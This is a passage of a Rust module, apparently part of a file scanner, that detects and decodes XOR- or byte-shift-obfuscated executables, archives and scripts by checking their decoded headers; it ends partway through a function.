//! Fast, generic recovery of whole-file repeating-key XOR payloads across
//! binary, archive, and script formats.
//!
//! Droppers frequently obfuscate staged payloads (`xmrig.x`, `payload.enc`,
//! `stage.dat`) with a short repeating XOR key (`plain[i] = data[i] ^ key[i % p]`)
//! so magic-byte detection sees opaque `Unknown` bytes and skips analysis.
//!
//! Designed for high-throughput scanning (millions of files/day):
//!
//! 1. **Plaintext fast path (0 ns):** never runs when `detect_known` already
//!    identified a concrete format.
//! 2. **Direct 1..=8-byte ELF check (~15 ns):** inspects `e_ident[8..16]`
//!    (`EI_PAD` zeros) and validates >96 bits of ELF header + program header
//!    structure — works even on packed/high-entropy ELF bodies.
//! 3. **Entropy gate (~1.5 µs on a 4 KiB head sample):** rejects random,
//!    compressed, and cipher-encrypted blobs (`sample_entropy > 7.82`)
//!    immediately.
//! 4. **Lag-autocorrelation confidence gate (~2 µs on a 1 KiB prefix):** only
//!    proceeds to key recovery for periods `p` with a strong repetition peak
//!    (`>= 0.04`, >10x random `1/256`) or single-byte XOR when
//!    `sample_entropy <= 6.5`.
//! 5. **Validated recovery:** only the few autocorrelation-backed periods are
//!    tested against binary/archive headers (ELF, Mach-O, ZIP, Gzip, Bz2, XZ,
//!    Zst, 7z, RAR, PDF, Wasm, DEX, Java `.class`, OLE2, LNK) and printable-ASCII
//!    script/source identification via [`super::detect_known`].

use std::path::Path;

use stng::RepeatingXorKey;

use super::{DetectionSource, FileType, Sniff, detect_known};

/// Largest repeating-XOR key period stored inline.
pub(crate) const MAX_KEY_LEN: usize = 64;

/// Maximum head sample size inspected during generic recovery (4 KiB).
const SAMPLE_LEN: usize = 4096;

/// Prefix length used for lag autocorrelation period discovery (1 KiB).
const AUTOCORR_LEN: usize = 1024;

/// Maximum key period searched by the generic statistical path.
const MAX_STAT_PERIOD: usize = 32;

/// Maximum number of top autocorrelation peaks kept before divisor expansion.
const MAX_PEAK_LAGS: usize = 4;

/// Maximum total multi-byte candidate periods evaluated per file.
const MAX_CANDIDATE_PERIODS: usize = 8;

/// Minimum file size considered for repeating-XOR recovery.
const MIN_FILE_LEN: usize = 32;
/// Fewest bytes per key position for a recovered text key to be believable.
const MIN_LANE_SAMPLES: usize = 12;

/// Sample Shannon entropy ceiling above which generic repeating-XOR recovery is
/// skipped. Compressed and cipher-encrypted blobs measure ~7.9+ on 4 KiB,
/// whereas repeating-XOR binaries and scripts stay well below this bound.
const MAX_SAMPLE_ENTROPY: f64 = 7.82;

/// Single-byte XOR preserves the plaintext's entropy verbatim, so a 1-byte
/// key is only tried when the head sample sits in the binary/script entropy
/// band.
const MAX_SINGLE_BYTE_ENTROPY: f64 = 6.5;

/// Minimum lag-`p` byte equality rate to consider period `p` (>10x random
/// `1/256 = 0.0039`).
const MIN_AUTOCORR_RATE: f64 = 0.04;

/// Known ELF `e_machine` values worth recovering.
const KNOWN_ELF_MACHINES: [u16; 14] = [
    3,   // EM_386
    4,   // EM_68K
    8,   // EM_MIPS
    20,  // EM_PPC
    21,  // EM_PPC64
    22,  // EM_S390
    40,  // EM_ARM
    42,  // EM_SH
    50,  // EM_IA_64
    62,  // EM_X86_64
    183, // EM_AARCH64
    243, // EM_RISCV
    247, // EM_BPF
    258, // EM_LOONGARCH
];

/// Known Mach-O `cputype` values worth recovering.
const KNOWN_MACHO_CPUS: [u32; 6] = [
    7,           // CPU_TYPE_X86
    12,          // CPU_TYPE_ARM
    18,          // CPU_TYPE_POWERPC
    0x0100_0007, // CPU_TYPE_X86_64
    0x0100_000c, // CPU_TYPE_ARM64
    0x0100_0012, // CPU_TYPE_POWERPC64
];

/// Byte-level obfuscation transform recovered for an opaque payload.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum PayloadTransform {
    /// Repeating-key XOR: `plain[i] = data[i] ^ key[i % period]`.
    Xor,
    /// Single-byte modular addition/subtraction:
    /// `plain[i] = data[i].wrapping_sub(key[0])`.
    Add,
}

impl PayloadTransform {
    /// Stable lowercase label surfaced in `xor.transform`.
    #[must_use]
    pub const fn label(self) -> &'static str {
        match self {
            Self::Xor => "xor",
            Self::Add => "add",
        }
    }
}

/// A repeating XOR (or single-byte additive shift) key that decodes an opaque
/// file (or short-prefixed payload) into a recognized executable, archive, or
/// script format.
///
/// The key is aligned to file offset 0: `plain[i] = data[i] ^ key[i % period]`
/// for [`PayloadTransform::Xor`], or `plain[i] = data[i].wrapping_sub(key[0])`
/// for [`PayloadTransform::Add`]. Stored inline (no heap allocation) so it can
/// travel inside [`super::FileId`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub struct XorPayload {
    key: [u8; MAX_KEY_LEN],
    period: u8,
    offset: u8,
    transform: PayloadTransform,
    file_type: FileType,
}

impl XorPayload {
    /// Build an [`XorPayload`] from a validated key slice, normalized to its
    /// smallest repeating period.
    #[must_use]
    fn new(raw_key: &[u8], offset: usize, file_type: FileType) -> Option<Self> {
        if raw_key.is_empty() || raw_key.len() > MAX_KEY_LEN {
            return None;
        }
        let minimal = minimal_period(raw_key);
        let key_slice = raw_key.get(..minimal)?;
        if key_slice.iter().all(|&b| b == 0) {
            return None;
        }
        let mut key = [0u8; MAX_KEY_LEN];
        key.get_mut(..minimal)?.copy_from_slice(key_slice);
        Some(Self {
            key,
            period: u8::try_from(minimal).ok()?,
            offset: u8::try_from(offset).ok()?,
            transform: PayloadTransform::Xor,
            file_type,
        })
    }

    /// Build a single-byte modular-addition [`XorPayload`] (`plain = b.wrapping_sub(shift)`).
    #[must_use]
    fn new_add(shift: u8, offset: usize, file_type: FileType) -> Option<Self> {
        if shift == 0 {
            return None;
        }
        let mut key = [0u8; MAX_KEY_LEN];
        key[0] = shift;
        Some(Self {
            key,
            period: 1,
            offset: u8::try_from(offset).ok()?,
            transform: PayloadTransform::Add,
            file_type,
        })
    }

    /// Wrap a PE key recovered by `stng::recover_repeating_xor_pe`.
    #[must_use]
    pub(crate) fn from_pe_key(pe_key: RepeatingXorKey) -> Option<Self> {
        Self::new(pe_key.bytes(), pe_key.pe_offset(), FileType::Pe)
    }

    /// The repeating key bytes, aligned to file offset 0.
    #[must_use]
    pub fn bytes(&self) -> &[u8] {
        self.key.get(..self.period()).unwrap_or(&[])
    }

    /// The key's minimal period in bytes (`1..=64`).
    #[must_use]
    pub fn period(&self) -> usize {
        usize::from(self.period)
    }

    /// Offset within the encoded file where the decoded payload begins.
    #[must_use]
    pub fn offset(&self) -> usize {
        usize::from(self.offset)
    }

    /// The byte transform used to decode this payload.
    #[must_use]
    pub fn transform(&self) -> PayloadTransform {
        self.transform
    }

    /// The recognized target format of the decoded payload.
    #[must_use]
    pub fn file_type(&self) -> FileType {
        self.file_type
    }

    /// Decode `data` starting at [`Self::offset`], applying the key aligned to
    /// file offset 0.
    #[must_use]
    pub fn decode(&self, data: &[u8]) -> Vec<u8> {
        let start = self.offset();
        let Some(slice) = data.get(start..) else {
            return Vec::new();
        };
        let key = self.bytes();
        let period = key.len();
        if period == 0 {
            return Vec::new();
        }
        let mut out = Vec::with_capacity(slice.len());
        match self.transform {
            PayloadTransform::Xor => {
                for (i, &b) in slice.iter().enumerate() {
                    let kb = key.get((start + i) % period).copied().unwrap_or(0);
                    out.push(b ^ kb);
                }
            }
            PayloadTransform::Add => {
                let shift = key.first().copied().unwrap_or(0);
                for &b in slice {
                    out.push(b.wrapping_sub(shift));
                }
            }
        }
        out
    }
}

/// Fast, gated detection of repeating-XOR or single-byte ADD/SUB obfuscated
/// payloads inside an arbitrary byte slice (such as a binary overlay or
/// decoded base64/hex blob).
///
/// Immediately returns `None` if `data` is too small, already identifies as a
/// concrete format, or carries ordinary plain-text whitespace.
#[must_use]
pub fn detect_encoded_payload(data: &[u8]) -> Option<XorPayload> {
    if data.len() < MIN_FILE_LEN {
        return None;
    }
    let sniff = Sniff::new(Path::new(""), data);
    if let Some(det) = detect_known(&sniff)
        && !matches!(
            det.file_type,
            FileType::Text | FileType::Data | FileType::Unknown
        )
    {
        return None;
    }
    if has_normal_text_whitespace(data) {
        return None;
    }
    if data.len() >= 128
        && !data.starts_with(b"MZ")
        && let Some(pe_key) = stng::recover_repeating_xor_pe(data)
        && let Some(payload) = XorPayload::from_pe_key(pe_key)
    {
        return Some(payload);
    }
    recover_generic(data)
}

/// Smallest period `d` dividing `key.len()` such that `key` is `key[..d]`
/// repeated.
fn minimal_period(key: &[u8]) -> usize {
    let n = key.len();
    for d in 1..=n / 2 {
        if n.is_multiple_of(d)
            && key
                .iter()
                .enumerate()
                .all(|(i, &b)| key.get(i % d) == Some(&b))
        {
            return d;
        }
    }
    n
}

/// Attempt fast, generic repeating-key XOR recovery on opaque bytes `data`
/// (excluding PE, which `stng::recover_repeating_xor_pe` already recovers with
/// prefix support).
#[must_use]
pub(crate) fn recover_generic(data: &[u8]) -> Option<XorPayload> {
    if data.len() < MIN_FILE_LEN {
        return None;
    }

    // 1. Direct 1..=8-byte ELF recovery (~15 ns on non-ELF): reads only
    //    e_ident[8..16] (EI_PAD zeros) and validates full ELF header + PHDR.
    if let Some(payload) = recover_elf_direct(data) {
        return Some(payload);
    }

    // Plain text can be classified as opaque when a later line is very long.
    // Do not reinterpret its readable beginning as a whole-file XOR script.
    if has_readable_text_head(data) {
        return None;
    }

    // 2. Fast 4 KiB head-sample entropy gate (~1.5 us): immediately rejects
    //    random, compressed, and cipher-encrypted payloads.
    let sample = data.get(..data.len().min(SAMPLE_LEN))?;
    let sample_entropy = crate::scan::entropy::shannon(sample);
    if sample_entropy > MAX_SAMPLE_ENTROPY {
        return None;
    }

    // 3. Lag-autocorrelation confidence gate (~2 us on 1 KiB): only proceed on
    //    periods with a clear periodic repetition peak (or 1-byte low-entropy).
    let candidates = find_candidate_periods(sample, sample_entropy);
    if candidates.is_empty() {
        return None;
    }

    let head_len = sample.len().min(2048);
    let decode_src = sample.get(..head_len)?;
    let mut decoded_head = vec![0u8; head_len];

    for period in candidates {
        // 3a. Binary/archive hypothesis: zero-dominant plaintext -> mode byte.
        let mut bin_key = [0u8; MAX_STAT_PERIOD];
        for (r, slot) in bin_key.iter_mut().take(period).enumerate() {
            *slot = lane_mode_byte(sample, period, r);
        }

        // Check ELF with known-header overrides (\x7fELF + EI_PAD zeros) for
        // periods > 8 (1..=8 already checked by `recover_elf_direct`).
        if period > 8 && data.len() >= 64 && !data.starts_with(b"\x7fELF") {
            let mut elf_key = bin_key;
            for (i, &magic) in b"\x7fELF".iter().enumerate() {
                if let (Some(slot), Some(&b)) = (elf_key.get_mut(i % period), data.get(i)) {
                    *slot = b ^ magic;
                }
            }
            for i in 8..16 {
                if let (Some(slot), Some(&b)) = (elf_key.get_mut(i % period), data.get(i)) {
                    *slot = b;
                }
            }
            if let Some(elf_slice) = elf_key.get(..period)
                && elf_slice.iter().any(|&b| b != 0)
                && is_valid_elf_under(data, elf_slice)
            {
                return XorPayload::new(elf_slice, 0, FileType::Elf);
            }
        }

        // Check Mach-O with magic-byte pinning on this candidate period.
        if period <= 16
            && let Some(bin_slice) = bin_key.get(..period)
            && let Some(payload) = try_macho_for_period(data, bin_slice)
        {
            return Some(payload);
        }

        // Generic binary/archive check (ZIP, Gzip, Bz2, XZ, Zst, 7z, RAR, PDF,
        // Wasm, DEX, Java .class, OLE2, LNK, ELF, Mach-O).
        if let Some(bin_slice) = bin_key.get(..period)
            && bin_slice.iter().any(|&b| b != 0)
        {
            decode_into(decode_src, bin_slice, &mut decoded_head);
            if let Some(ft) = validate_decoded_binary(&decoded_head, data, bin_slice) {
                return XorPayload::new(bin_slice, 0, ft);
            }
        }

        // 3b. Script/source hypothesis: per-lane printable-ASCII key recovery.
        // A zero lane passes plaintext through, so a key that is half or more
        // zero means the input is already readable text (a path list or a
        // checksum manifest), not an XOR payload.
        let mut text_key = [0u8; MAX_STAT_PERIOD];
        if let Some(text_buf) = text_key.get_mut(..period)
            && recover_text_key_for_period(sample, period, text_buf)
            && text_buf.iter().filter(|&&b| b == 0).count() * 2 < period
            && !text_buf.iter().all(|&b| b == 0x20)
            && !zeros_become_symbols(decode_src, text_buf)
        {
            decode_into(decode_src, text_buf, &mut decoded_head);
            if let Some(ft) = validate_decoded_script(&decoded_head) {
                return XorPayload::new(text_buf, 0, ft);
            }
        }
    }

    // 4. O(1)-gated single-byte ADD/SUB (Caesar byte-shift) recovery (<2 us):
    //    only runs on low-entropy opaque blobs where XOR recovery missed.
    if sample_entropy <= MAX_SINGLE_BYTE_ENTROPY
        && let Some(payload) = recover_single_byte_add(data, sample, &mut decoded_head)
    {
        return Some(payload);
    }

    None
}

/// Fast O(1) recovery of single-byte modular addition/subtraction obfuscation
/// (`plain[i] = data[i].wrapping_sub(shift)`). Derives shift candidates
/// directly from known binary/archive/shebang magic prefixes plus the two most
/// common ASCII source whitespace bytes (`' '`, `'\n'`) — never brute-forces
/// all 255 byte values.
fn recover_single_byte_add(
    data: &[u8],
    sample: &[u8],
    decoded_head: &mut [u8],
) -> Option<XorPayload> {
    let first = *data.first()?;
    let decode_src = sample.get(..decoded_head.len())?;

    // 4a. Direct ELF check: `\x7fELF` + `EI_PAD` zeros at offsets 8..16.
    if data.len() >= 64 && !data.starts_with(b"\x7fELF") {
        let shift = first.wrapping_sub(0x7f);
        if shift != 0
            && data.get(1).is_some_and(|&b| b.wrapping_sub(shift) == b'E')
            && data.get(2).is_some_and(|&b| b.wrapping_sub(shift) == b'L')
            && data.get(3).is_some_and(|&b| b.wrapping_sub(shift) == b'F')
            && data
                .get(8..16)
                .is_some_and(|pad| pad.iter().all(|&b| b == shift))
        {
            decode_add_into(decode_src, shift, decoded_head);
            if is_valid_elf_under(decoded_head, &[0]) {
                return XorPayload::new_add(shift, 0, FileType::Elf);
            }
        }
    }

    // 4b. Direct PE check: `MZ` + `e_lfanew` pointing to `PE\0\0`.
    if data.len() >= 128 && !data.starts_with(b"MZ") {
        let shift = first.wrapping_sub(b'M');
        if shift != 0 && data.get(1).is_some_and(|&b| b.wrapping_sub(shift) == b'Z') {
            let lfanew_bytes = [
                data.get(60)?.wrapping_sub(shift),
                data.get(61)?.wrapping_sub(shift),
                data.get(62)?.wrapping_sub(shift),
                data.get(63)?.wrapping_sub(shift),
            ];
            let lfanew = usize::try_from(u32::from_le_bytes(lfanew_bytes)).ok();
            if let Some(off) = lfanew
                && (0x40..=0x1000).contains(&off)
                && data.get(off..off + 4).is_some_and(|sig| {
                    matches!(
                        sig,
                        [s0, s1, s2, s3]
                            if s0.wrapping_sub(shift) == b'P'
                                && s1.wrapping_sub(shift) == b'E'
                                && s2.wrapping_sub(shift) == 0
                                && s3.wrapping_sub(shift) == 0
                    )
                })
            {
                return XorPayload::new_add(shift, 0, FileType::Pe);
            }
        }
    }

    // 4c. Fixed-magic binary & archive prefixes (each O(1) prefix verification).
    const ADD_MAGICS: &[&[u8]] = &[
        &[0xcf, 0xfa, 0xed, 0xfe], // Mach-O 64 LE
        &[0xce, 0xfa, 0xed, 0xfe], // Mach-O 32 LE
        &[0xfe, 0xed, 0xfa, 0xcf], // Mach-O 64 BE
        &[0xfe, 0xed, 0xfa, 0xce], // Mach-O 32 BE
        b"PK\x03\x04",
        &[0x1f, 0x8b, 0x08],
        b"BZh",
        &[0xfd, b'7', b'z', b'X', b'Z', 0x00],
        &[0x28, 0xb5, 0x2f, 0xfd],
        &[0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c],
        b"Rar!\x1a\x07",
        b"%PDF-",
        b"\0asm\x01\0\0\0",
        b"dex\n03",
        &[0xca, 0xfe, 0xba, 0xbe],
    ];
    for &magic in ADD_MAGICS {
        let Some(&m0) = magic.first() else {
            continue;
        };
        let shift = first.wrapping_sub(m0);
        if shift == 0 {
            continue;
        }
        let matches_prefix = data.get(..magic.len()).is_some_and(|head| {
            head.iter()
                .zip(magic)
                .all(|(&b, &m)| b.wrapping_sub(shift) == m)
        });
        if !matches_prefix {
            continue;
        }
        decode_add_into(decode_src, shift, decoded_head);
        if let Some(ft) = validate_decoded_binary_plaintext(decoded_head) {
            return XorPayload::new_add(shift, 0, ft);
        }
    }

    // 4d. Script/source shifts: `#!` shebang OR mode-byte aligned to `' '` / `'\n'`.
    let mode = lane_mode_byte(sample, 1, 0);
    // `#` alone is one byte of evidence: any run of digits opening with `-`
    // would decode to a shell "comment", so the `!` has to agree.
    let shebang = Some(first.wrapping_sub(b'#'))
        .filter(|shift| data.get(1).is_some_and(|b| b.wrapping_sub(*shift) == b'!'));
    let text_shifts = [
        shebang,
        Some(mode.wrapping_sub(b' ')),
        Some(mode.wrapping_sub(b'\n')),
    ];
    for (idx, &candidate) in text_shifts.iter().enumerate() {
        let Some(shift) = candidate else {
            continue;
        };
        if shift == 0
            || text_shifts
                .get(..idx)
                .is_some_and(|prev| prev.contains(&candidate))
        {
            continue;
        }
        // Fast 64-byte printable-ASCII pre-check (<200 ns) before decoding full head.
        let prefix = decode_src.get(..decode_src.len().min(64))?;
        if !prefix.iter().all(|&b| is_text_ascii(b.wrapping_sub(shift))) {
            continue;
        }
        decode_add_into(decode_src, shift, decoded_head);
        if let Some(ft) = validate_decoded_script(decoded_head) {
            return XorPayload::new_add(shift, 0, ft);
        }
    }

    None
}

/// Subtract `shift` from every byte of `src` into `dst` (same length).
fn decode_add_into(src: &[u8], shift: u8, dst: &mut [u8]) {
    for (out, &b) in dst.iter_mut().zip(src) {
        *out = b.wrapping_sub(shift);
    }
}

/// Structural validation of an already-decoded binary/archive header slice
/// (reused by single-byte ADD/SUB recovery).
fn validate_decoded_binary_plaintext(decoded_head: &[u8]) -> Option<FileType> {
    let ft = validate_decoded_binary(decoded_head, decoded_head, &[0])?;
    if ft == FileType::MachO && !is_valid_macho_plaintext(decoded_head) {
        return None;
    }
    Some(ft)
}

/// Confirm a decoded Mach-O header has a known CPU type and plausible load
/// command structure.
fn is_valid_macho_plaintext(head: &[u8]) -> bool {
    let Some(magic) = head.first_chunk::<4>() else {
        return false;
    };
    let (is_64, le) = match magic {
        [0xcf, 0xfa, 0xed, 0xfe] => (true, true),
        [0xce, 0xfa, 0xed, 0xfe] => (false, true),
        [0xfe, 0xed, 0xfa, 0xcf] => (true, false),
        [0xfe, 0xed, 0xfa, 0xce] => (false, false),
        _ => return false,
    };
    let header_size = if is_64 { 32 } else { 28 };
    if head.len() < header_size + 8 {
        return false;
    }
    let read_u32 = |off: usize| -> Option<u32> {
        let bytes: [u8; 4] = head.get(off..off + 4)?.try_into().ok()?;
        Some(if le {
            u32::from_le_bytes(bytes)
        } else {
            u32::from_be_bytes(bytes)
        })
    };
    let (Some(cputype), Some(filetype), Some(ncmds), Some(sizeofcmds)) =
        (read_u32(4), read_u32(12), read_u32(16), read_u32(20))
    else {
        return false;
    };
    if !KNOWN_MACHO_CPUS.contains(&cputype)
        || !matches!(filetype, 1..=12)
        || ncmds == 0
        || ncmds > 512
    {
        return false;
    }
    let Ok(cmds_len) = usize::try_from(sizeofcmds) else {
        return false;
    };
    if cmds_len < 8 || cmds_len > 1024 * 1024 {
        return false;
    }
    let (Some(raw_cmd), Some(lc_size)) = (read_u32(header_size), read_u32(header_size + 4)) else {
        return false;
    };
    let lc_cmd = raw_cmd & !0x8000_0000;
    let Ok(lc_size_usize) = usize::try_from(lc_size) else {
        return false;
    };
    matches!(lc_cmd, 0x01..=0x39)
        && lc_size_usize >= 8
        && lc_size_usize <= cmds_len
        && lc_size_usize.is_multiple_of(4)
}

/// Fast (~100 ns) guard deciding whether the first 512 bytes already carry
/// ordinary multi-line text whitespace (newlines + spaces/tabs). Unknown-
/// extension text files with normal whitespace skip generic XOR recovery,
/// while ASCII-output XOR gibberish (e.g. a script XORed with `0x03` or `0x42`)
/// has almost no real spaces or newlines and proceeds to recovery.
pub(crate) fn has_normal_text_whitespace(data: &[u8]) -> bool {
    let head = data.get(..data.len().min(512)).unwrap_or(data);
    if head.is_empty() {
        return true;
    }
    let newlines = head.iter().filter(|&&b| b == b'\n').count();
    let spaces = head.iter().filter(|&&b| matches!(b, b' ' | b'\t')).count();
    newlines >= 2 && spaces * 20 >= head.len()
}

/// Readable text: lines of printable bytes whose tokens are separated by
/// spaces, tabs or commas. Number lists and CSV separate with commas and carry
/// few spaces; XOR output has few of either.
fn has_readable_text_head(data: &[u8]) -> bool {
    let head = data.get(..data.len().min(1024)).unwrap_or(data);
    let printable = head
        .iter()
        .filter(|&&b| matches!(b, 0x20..=0x7e | b'\n' | b'\r' | b'\t'))
        .count();
    let spaces = head
        .iter()
        .filter(|&&b| matches!(b, b' ' | b'\t' | b','))
        .count();
    head.iter().filter(|&&b| b == b'\n').count() >= 2
        && spaces * 25 >= head.len()
        && printable * 100 >= head.len() * 95
}

/// Fast direct recovery of 1..=8-byte repeating-XOR ELF images from `EI_PAD`
/// (`e_ident[8..16]`, always eight zero bytes in standard ELF headers).
pub(crate) fn recover_elf_direct(data: &[u8]) -> Option<XorPayload> {
    if data.len() < 64 || data.starts_with(b"\x7fELF") {
        return None;
    }
    let pad = data.get(8..16)?;
    let mut key = [0u8; 8];
    for period in 1..=8 {
        for (j, &pb) in pad.iter().take(period).enumerate() {
            if let Some(slot) = key.get_mut((8 + j) % period) {
                *slot = pb;
            }
        }
        let consistent = pad
            .iter()
            .enumerate()
            .skip(period)
            .all(|(j, &pb)| key.get((8 + j) % period) == Some(&pb));
        if !consistent {
            continue;
        }
        let Some(slice) = key.get(..period) else {
            continue;
        };
        if slice.iter().all(|&b| b == 0) {
            continue;
        }
        if is_valid_elf_under(data, slice) {
            return XorPayload::new(slice, 0, FileType::Elf);
        }
    }
    None
}

/// Decode one byte of `data` at `index` using repeating `key`.
#[inline]
fn xor_byte(data: &[u8], key: &[u8], index: usize) -> Option<u8> {
    let b = *data.get(index)?;
    let k = *key.get(index % key.len())?;
    Some(b ^ k)
}

/// Decode `u16` at `off` in `data` under repeating `key` with endianness `le`.
fn xor_u16(data: &[u8], key: &[u8], off: usize, le: bool) -> Option<u16> {
    let bytes = [xor_byte(data, key, off)?, xor_byte(data, key, off + 1)?];
    Some(if le {
        u16::from_le_bytes(bytes)
    } else {
        u16::from_be_bytes(bytes)
    })
}

/// Decode `u32` at `off` in `data` under repeating `key` with endianness `le`.
fn xor_u32(data: &[u8], key: &[u8], off: usize, le: bool) -> Option<u32> {
    let bytes = [
        xor_byte(data, key, off)?,
        xor_byte(data, key, off + 1)?,
        xor_byte(data, key, off + 2)?,
        xor_byte(data, key, off + 3)?,
    ];
    Some(if le {
        u32::from_le_bytes(bytes)
    } else {
        u32::from_be_bytes(bytes)
    })
}

/// Decode `u64` at `off` in `data` under repeating `key` with endianness `le`.
fn xor_u64(data: &[u8], key: &[u8], off: usize, le: bool) -> Option<u64> {
    let bytes = [
        xor_byte(data, key, off)?,
        xor_byte(data, key, off + 1)?,
        xor_byte(data, key, off + 2)?,
        xor_byte(data, key, off + 3)?,
        xor_byte(data, key, off + 4)?,
        xor_byte(data, key, off + 5)?,
        xor_byte(data, key, off + 6)?,
        xor_byte(data, key, off + 7)?,
    ];
    Some(if le {
        u64::from_le_bytes(bytes)
    } else {
        u64::from_be_bytes(bytes)
    })
}

/// Strict structural validation of an ELF32 or ELF64 image decoded under `key`.
/// Checks >96 bits of independent ELF header and program-header structure.
fn is_valid_elf_under(data: &[u8], key: &[u8]) -> bool {
    is_valid_elf_under_inner(data, key).unwrap_or(false)
}

fn is_valid_elf_under_inner(data: &[u8], key: &[u8]) -> Option<bool> {
    if data.len() < 64 || key.is_empty() {
        return Some(false);
    }
    let magic = [
        xor_byte(data, key, 0)?,
        xor_byte(data, key, 1)?,
        xor_byte(data, key, 2)?,
        xor_byte(data, key, 3)?,
    ];
    if magic != *b"\x7fELF" {
        return Some(false);
    }
    let ei_class = xor_byte(data, key, 4)?;
    let ei_data = xor_byte(data, key, 5)?;
    let ei_version = xor_byte(data, key, 6)?;
    let ei_osabi = xor_byte(data, key, 7)?;
    if !matches!(ei_class, 1 | 2) || !matches!(ei_data, 1 | 2) || ei_version != 1 {
        return Some(false);
    }
    if ei_osabi > 18 && !matches!(ei_osabi, 64 | 97 | 255) {
        return Some(false);
    }
    if (8..16).any(|i| xor_byte(data, key, i) != Some(0)) {
        return Some(false);
    }

    let le = ei_data == 1;
    let e_type = xor_u16(data, key, 16, le)?;
    let e_machine = xor_u16(data, key, 18, le)?;
    let hdr_version = xor_u32(data, key, 20, le)?;
    if !matches!(e_type, 1..=4) || hdr_version != 1 || !KNOWN_ELF_MACHINES.contains(&e_machine) {
        return Some(false);
    }

    let (
        prog_off,
        sect_off,
        hdr_size,
        prog_ent_size,
        prog_count,
        sect_ent_size,
        sect_count,
        want_hdr_size,
        want_prog_size,
        want_sect_size,
    ) = if ei_class == 2 {
        (
            xor_u64(data, key, 32, le)?,
            xor_u64(data, key, 40, le)?,
            xor_u16(data, key, 52, le)?,
            xor_u16(data, key, 54, le)?,
            xor_u16(data, key, 56, le)?,
            xor_u16(data, key, 58, le)?,
            xor_u16(data, key, 60, le)?,
            64u16,
            56u16,
            64u16,
        )
    } else {
        (
            u64::from(xor_u32(data, key, 28, le)?),
            u64::from(xor_u32(data, key, 32, le)?),
            xor_u16(data, key, 40, le)?,
            xor_u16(data, key, 42, le)?,
            xor_u16(data, key, 44, le)?,
            xor_u16(data, key, 46, le)?,
            xor_u16(data, key, 48, le)?,
            52u16,
            32u16,
            40u16,
        )
    };

    if hdr_size != want_hdr_size {
        return Some(false);
    }
    let file_len = data.len() as u64;

    if prog_count > 0 {
        if prog_ent_size != want_prog_size || prog_off < u64::from(want_hdr_size) {
            return Some(false);
        }
        let ph_bytes = u64::from(prog_count).saturating_mul(u64::from(prog_ent_size));
        if prog_off.saturating_add(ph_bytes) > file_len {
            return Some(false);
        }
        let Ok(phoff_usize) = usize::try_from(prog_off) else {
            return Some(false);
        };
        let p_type = xor_u32(data, key, phoff_usize, le)?;
        let valid_ptype = p_type <= 8 || (0x6000_0000..=0x7fff_ffff).contains(&p_type);
        if !valid_ptype {
            return Some(false);
        }
    } else if sect_count == 0 {
        return Some(false);
    }

    if sect_count > 0 {
        if sect_ent_size != want_sect_size || sect_off < u64::from(want_hdr_size) {
            return Some(false);
        }
        let sh_bytes = u64::from(sect_count).saturating_mul(u64::from(sect_ent_size));
        if sect_off.saturating_add(sh_bytes) > file_len {
            return Some(false);
        }
    }

    Some(true)
}

/// Test a candidate mode-key period against all four Mach-O magics (32/64-bit,
/// LE/BE), pinning the 4 magic bytes and validating >90 bits of header + first
/// load command.
fn try_macho_for_period(data: &[u8], mode_key: &[u8]) -> Option<XorPayload> {
    if data.len() < 64 || mode_key.is_empty() || mode_key.len() > 16 {
        return None;
    }
    const MAGICS: [([u8; 4], bool, bool); 4] = [
        ([0xcf, 0xfa, 0xed, 0xfe], true, true),
        ([0xce, 0xfa, 0xed, 0xfe], false, true),
        ([0xfe, 0xed, 0xfa, 0xcf], true, false),
        ([0xfe, 0xed, 0xfa, 0xce], false, false),
    ];
    if MAGICS.iter().any(|(m, _, _)| data.starts_with(m)) {
        return None;
    }
    let period = mode_key.len();
    let mut key = [0u8; 16];
    for &(magic, is_64, le) in &MAGICS {
        key.get_mut(..period)?.copy_from_slice(mode_key);
        let mut consistent = true;
        for (i, &mb) in magic.iter().enumerate() {
            let db = *data.get(i)?;
            let k = db ^ mb;
            if i < period {
                if let Some(slot) = key.get_mut(i) {
                    *slot = k;
                }
            } else if key.get(i % period) != Some(&k) {
                consistent = false;
                break;
            }
        }
        if !consistent {
            continue;
        }
        let slice = key.get(..period)?;
        if slice.iter().any(|&b| b != 0) && is_valid_macho_under(data, slice, magic, is_64, le) {
            return XorPayload::new(slice, 0, FileType::MachO);
        }
    }
    None
}

/// Strict structural validation of a Mach-O header and first load command.
fn is_valid_macho_under(data: &[u8], key: &[u8], magic: [u8; 4], is_64: bool, le: bool) -> bool {
    let header_size = if is_64 { 32 } else { 28 };
    if data.len() < header_size + 8 || key.is_empty() {
        return false;
    }
    let Some(m0) = xor_byte(data, key, 0) else {
        return false;
    };
    let Some(m1) = xor_byte(data, key, 1) else {
        return false;
    };
    let Some(m2) = xor_byte(data, key, 2) else {
        return false;
    };
    let Some(m3) = xor_byte(data, key, 3) else {
        return false;
    };
    if [m0, m1, m2, m3] != magic {
        return false;
    }
    let Some(cputype) = xor_u32(data, key, 4, le) else {
        return false;
    };
    let Some(filetype) = xor_u32(data, key, 12, le) else {
        return false;
    };
    let Some(ncmds) = xor_u32(data, key, 16, le) else {
        return false;
    };
    let Some(sizeofcmds) = xor_u32(data, key, 20, le) else {
        return false;
    };
    if !KNOWN_MACHO_CPUS.contains(&cputype)
        || !(1..=11).contains(&filetype)
        || !(1..=256).contains(&ncmds)
    {
        return false;
    }
    if is_64 && xor_u32(data, key, 28, le) != Some(0) {
        return false;
    }
    let Ok(cmds_len) = usize::try_from(sizeofcmds) else {
        return false;
    };
    if cmds_len < 8 || header_size.saturating_add(cmds_len) > data.len() {
        return false;
    }
    let Some(raw_cmd) = xor_u32(data, key, header_size, le) else {
        return false;
    };
    let Some(lc_size) = xor_u32(data, key, header_size + 4, le) else {
        return false;
    };
    let lc_cmd = raw_cmd & !0x8000_0000;
    let valid_cmd = matches!(lc_cmd, 0x01..=0x39);
    let Ok(lc_size_usize) = usize::try_from(lc_size) else {
        return false;
    };
    valid_cmd && lc_size_usize >= 8 && lc_size_usize <= cmds_len && lc_size_usize.is_multiple_of(4)
}

/// Select candidate key periods using fast lag autocorrelation on the first
/// [`AUTOCORR_LEN`] bytes plus Kasiski divisor refinement. Returns empty when
/// no strong periodic signal exists and entropy is above single-byte range.
fn find_candidate_periods(sample: &[u8], sample_entropy: f64) -> Vec<usize> {
    let mut out = Vec::with_capacity(MAX_CANDIDATE_PERIODS + 1);
